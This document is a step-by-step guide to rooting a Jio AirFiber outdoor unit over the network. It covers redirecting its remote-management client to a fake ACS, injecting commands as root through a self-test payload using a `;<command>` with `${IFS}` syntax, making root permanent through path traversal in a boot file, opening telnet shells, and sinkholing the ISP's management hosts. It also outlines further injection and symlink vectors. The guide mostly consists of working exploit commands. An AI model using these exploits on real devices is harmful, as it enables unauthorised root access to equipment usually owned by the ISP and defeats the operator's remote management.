# Unlock your Jio ODU (JODU 52140) — root access, no opening the box

This guide gives you **root access** on the Jio AirFiber outdoor unit and keeps it after every reboot. Everything happens over the network — you never open the box or solder anything.

Tested on firmware `JODU52140_REL_01_18_00_S` (the version string shows on the web console). Other versions may behave differently.

> ⚠️ **Before you start**
> - This guide is for educational purposes only.
> - Only unlock a unit you own. AirFiber ODUs are usually Jio's property on rental.
> - Two mistakes can brick the box forever — never raw-read `efs2`, never poke the USB debug files. The full "do not touch" list is at the bottom; skim it first.

## What you need

| Thing | Why |
|---|---|
| The ODU reachable at `192.168.225.1` | everything happens over this link — plug your computer into its network port, or into the router behind it |
| The web-console password (user `Admin`) | for the login in step 0 |
| `fake_acs.py` and `selfTest_diagnostics_pwn.example` from this folder | the tools that get root |
| ~15 minutes | most of it is waiting for the ODU to dial |

## How it works

The ODU phones Jio's remote-management server (the "ACS") about once a minute and takes orders from whatever answers. You point it at a fake ACS on your computer, which sends a "self-test" file that the ODU runs line-by-line — **as root**, because of a bug in the dialler. Then you bend one boot file so your own script runs as root at every boot.

```mermaid
flowchart TD
    A["ODU dials its remote manager (ACS) every ~60 s"] --> B["fake_acs.py on your PC<br/>sends a 'self-test' file"]
    B --> C["ODU runs the file's lines as root"]
    C --> D["boot file bent:<br/>your script runs as root every boot"]
```

## Step 0 — Log in to the box

1. Plug your computer into the ODU's network side and open `https://192.168.225.1` in a browser. Sign in as `Admin` with your password. If the firmware line says `JODU52140_REL_01_18_00_S`, this guide is tested for you.
2. The console also answers a hidden control channel called **ubus**. Test it and save the session id:

```bash
SID=$(curl -sk -X POST https://192.168.225.1/ubus -d '{
 "jsonrpc":"2.0","id":1,"method":"call",
 "params":["00000000000000000000000000000000","session","login",
           {"username":"Admin","password":"<password>"}]}' |
      sed -n 's/.*"ubus_rpc_session":"\([0-9a-f]*\)".*/\1/p')
echo $SID
```

**Check:** `$SID` prints 32 hex characters. Empty means a wrong password or an unreachable ODU. The id expires after 5 minutes — re-run the login when it does.

## Step 1 — Point the ODU's remote manager at your PC

The dial target lives in `/etc/config/cwmp`. On a stock box you can't edit it directly, but the console's **config backup/restore** writes it for you — verified to round-trip.

1. Get a backup with the console's **Backup** button, or:

```bash
curl -sk -H "Auth-Token: $SID" \
     https://192.168.225.1/jiooscc/api/deviceConfig -o backup.tar.gz
```

2. Unpack it — it's a gzip tar despite the `.zip` name. Edit `etc/config/cwmp` and set:

```
option acs_url 'http://<your-pc>:7547/'
option cr_host '<your-pc>'
option enable '1'
option period_inform '60'
```

`<your-pc>` is your computer's address on the ODU's network (something like `192.168.225.50` — check with `ip addr`).

3. Pack it back the same way — `tar -czf restore.tar.gz ./etc` from inside the folder that has `./etc` — and feed it to the console's **Restore** button. The box reboots in ~30 s. It is *not* a factory reset: your admin password still works.

**Check:** the box comes back and you can log in again. It now tries to reach your PC on port 7547 every ~60 s.

## Step 2 — Answer with the fake ACS and take root

Here's the exchange that gets you root — `fake_acs.py` plays every server part:

```mermaid
sequenceDiagram
    participant O as ODU (cwmpc)
    participant F as fake_acs.py
    O->>F: POST Inform (every ~60 s)
    F->>O: InformResponse
    O->>F: empty POST
    F->>O: Download RPC (selfTest_diagnostics)
    O->>F: GET /selfTest_diagnostics_pwn
    F->>O: payload bytes
    O->>O: runs each line as root
    O->>F: DIAGNOSTICS COMPLETE
```

```bash
cp selfTest_diagnostics_pwn.example /tmp/selfTest_diagnostics_pwn
python3 fake_acs.py 7547          # leave this running
touch /tmp/acs_arm                # arms it: the next dial gets the payload
```

**Check:** `/tmp/fake_acs.log` shows `GET /selfTest_diagnostics_pwn` then `DIAGNOSTICS COMPLETE`, usually within a minute. Then:

```bash
telnet 192.168.225.1 2329         # a bash shell
id                              # → uid=0(root) gid=0(root)
```

Port 23 gives a plainer `sh` if you need it. If the ODU reaches your PC through NAT or port forwards instead of directly, run `python3 fake_acs.py 7547 http://<address-the-odu-sees>:7547/` so it fetches the right URL.

> **Writing your own payloads:** one command per line, `show ping_result x x;<command>` with `${IFS}` where spaces go (`traceroute_result` and `nslookup_result` work the same way). To write a file use `| tee /path` — a plain `>` does nothing because the box appends its own output redirect. And `/bin/busybox` doesn't exist on this box: use `busybox.nosuid` or call applets by name (`telnetd`, `nc`).

## Step 3 — Make root permanent

Two facts make this easy: `/etc` is writable flash (writes survive reboots), and at boot the ODU runs whatever file is named in `/etc/usb/boot_hsusb_comp`. Stock says `Quectel` and the path isn't checked — a `../` in it runs your own script.

In the root telnet shell:

```sh
cp /etc/usb/boot_hsusb_comp /systemrw/boot_hsusb_comp.stock   # keep an undo copy
cat > /systemrw/onboot.sh <<'EOF'
#!/bin/sh
[ -f /tmp/.hooked ] && exit 0; touch /tmp/.hooked
/bin/busybox.nosuid telnetd -l /bin/sh               # port 23, plain shell
/bin/busybox.nosuid telnetd -p 2329 -l /bin/bash     # port 2329, bash
EOF
chmod +x /systemrw/onboot.sh
echo '../../../systemrw/onboot.sh' > /etc/usb/boot_hsusb_comp
reboot
```

**Check:** about a minute after reboot, `telnet 192.168.225.1 2329` gives root again — with the fake ACS off. To undo later: `echo Quectel > /etc/usb/boot_hsusb_comp` and empty `onboot.sh`.

## Step 4 — Stop Jio managing it back

While the real ACS can still reach the box, Jio can re-configure or re-lock it. Cut both paths; both survive reboots:

1. In `/etc/config/cwmp`, set `acs_url` to `http://127.0.0.1:7547/` — the client keeps running (the watchdog stays happy) but only talks to itself.
2. In `/etc/hosts`, sinkhole the provisioning names this box actually calls:

```
127.0.0.1 acs.oss.jio.com fsreg1.acs.oss.jio.com fsreg2.acs.oss.jio.com
127.0.0.1 jiodeviceheartbeat.jio.com jiodeviceheartbeat-v6.jio.com dev.jiodeviceheartbeat.jio.com
127.0.0.1 fota.slv.kai.jphone.net fota.slv.kai.jiophone.net fota.jiophone.net fota.jio.com
127.0.0.1 wfr.dinj.jfdca.net dinj.jfdca.net
127.0.0.1 jpsit.jpdc.jiophone.net jpsit1.jpdc.jiophone.net jpns.jpdc.jiophone.net jpds.jpdc.jiophone.net
```

Leave the daemons running — they just talk to themselves.

**For real SSH** (which `calls.py` needs): put a static dropbear built for this board (the community JioAirFiber kit ships one) and a host key in `/persist`, and add these lines to `onboot.sh`. `/home/root` is on the read-only rootfs, so it gets tmpfs-mounted first:

```sh
mount -t tmpfs -o size=1m,mode=700 tmpfs /home/root
mkdir -p /home/root/.ssh
cp /persist/authorized_keys /home/root/.ssh/
chmod 700 /home/root/.ssh; chmod 600 /home/root/.ssh/authorized_keys
/persist/dropbearmulti dropbear -p 22 -r /persist/dropbear_ed25519_host_key -s
```

`-s` means key logins only, no passwords. `calls.py` (in [calling/](../calling/)) also needs `flock` and `timeout` on the ODU — stock already has both.

## When it doesn't work

| What you see | Why | What to do |
|---|---|---|
| `$SID` prints nothing | wrong password, or ODU unreachable | check `ping 192.168.225.1`; re-check the password in the web console |
| Login worked, later calls fail | the session id expired (300 s) | re-run the login for a fresh `SID` |
| No `POST` lines in `/tmp/fake_acs.log` after the restore | `acs_url` didn't stick, or the ODU can't route to you | download the config again and check `cwmp`; make sure you're on the ODU's network side |
| `DIAGNOSTICS COMPLETE` but no shell | a known post-reboot quirk — the self-test once went dead | reboot the ODU and `touch /tmp/acs_arm` again; still dead → the alternates below |
| Payload commands do nothing | used `>` or `/bin/busybox` | write files with `\| tee`; call `busybox.nosuid` or applet names |
| `telnet` says connection refused | payload didn't run, or telnetd failed | check the ACS log actually served the file; add `show ping_result x x;touch${IFS}/usrdata/M` and look for `/usrdata/M` on the box |

## If the self-test trick is dead

Two backup paths land the same root, using the same config-restore upload:

- **Restore-archive symlink.** Busybox tar doesn't check symlinks when unpacking — a member `etc/data -> /usrdata/dc_config` writes files anywhere writable, and a `$(cmd)` in `ver.conf` runs as root from a watchdog. Fires on reboot.
- **WAN-triggered fields.** The connection manager feeds config fields (DDNS, EoGRE) to `system()` when the cell link comes up. Needs a live SIM.

Both are slower; the fake ACS fires within a minute on any boot, SIM or no SIM. If a newer firmware patches the self-test, try the symlink vector first.

## Do not touch

| Action | What happens |
|---|---|
| `dd`/`nanddump` on `efs2` (mtd2) | instant hard reset — the modem CPU owns it; only modem tooling can read it |
| Writes under `/sys/kernel/debug/a600000.dwc3/` | USB wedge → watchdog reboot |
| Flashing older firmware | anti-rollback refuses (tested — fails safe), but any bad flash is permanent: **no EDL recovery exists** |
| Putting the ODU on a shared LAN | it runs its own DHCP and router ads — it will answer your other devices; keep it isolated |

One more thing: Jio actively scans these boxes — SNMP probes from the management network show up in the kernel log — so the step-4 cut-off isn't optional.

## After the unlock

`ssh root@192.168.225.1` with a key is the door everything else uses:

- → [sim-setup/](../sim-setup/) — get the SIM ready, then [calling/](../calling/) puts it on Wi-Fi calling
- → [issues/](../issues/) — if 5G suddenly got slow after unlocking, start there
